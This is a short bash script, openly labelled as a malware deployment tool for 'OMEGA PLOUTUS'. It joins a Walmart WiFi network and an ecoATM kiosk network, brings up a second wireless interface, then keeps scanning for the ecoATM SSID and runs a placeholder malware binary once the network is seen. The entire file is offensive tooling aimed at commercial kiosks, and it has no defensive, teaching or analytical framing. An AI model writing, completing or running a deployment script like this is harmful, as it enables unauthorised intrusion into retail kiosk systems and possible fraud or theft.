#!/bin/bash
# OMEGA PLOUTUS - WiFi Connection and Malware Deployment Script
# Connects to Walmart WiFi and ecoATM WiFi, then sniffs for ecoATM SSID to deploy malware

# Check if nmcli is installed, install if not
if ! command -v nmcli &> /dev/null; then
    echo "nmcli not found. Installing NetworkManager..."
    if command -v apt &> /dev/null; then
        sudo apt update && sudo apt install -y network-manager
    elif command -v yum &> /dev/null; then
        sudo yum install -y NetworkManager
    elif command -v dnf &> /dev/null; then
        sudo dnf install -y NetworkManager
    elif command -v pacman &> /dev/null; then
        sudo pacman -S --noconfirm networkmanager
    else
        echo "Unable to install NetworkManager. Please install it manually."
        exit 1
    fi
    sudo systemctl enable NetworkManager
    sudo systemctl start NetworkManager
fi

# Connect to Walmart WiFi
nmcli device wifi connect "walmartwifi"

# Create a secondary WiFi interface
sudo ip link set wlan0 down
sudo iw dev wlan0 interface add wlan1 type managed
sudo ip link set wlan1 up
# Edit this IP address to the one needed for the network config
sudo ip addr add 192.168.1.100/24 dev wlan1

# Connect the second interface to ecoATM WiFi
nmcli device wifi connect "ecoATM" ifname wlan1

# Define the target SSID and malware path
TARGET_SSID="ecoATM"
MALWARE_PATH="/path/to/your/malware"  # Update this path to your actual malware

# Function to check if the target SSID is in range
check_ssid() {
    iw dev wlan0 scan | grep -q "$TARGET_SSID"
}

# Wait for the target SSID and deploy malware
while true; do
    if check_ssid; then
        echo "ecoATM SSID detected. Deploying malware..."
        chmod +x $MALWARE_PATH
        $MALWARE_PATH > /dev/null 2>&1
        break
    fi
    sleep 5
done
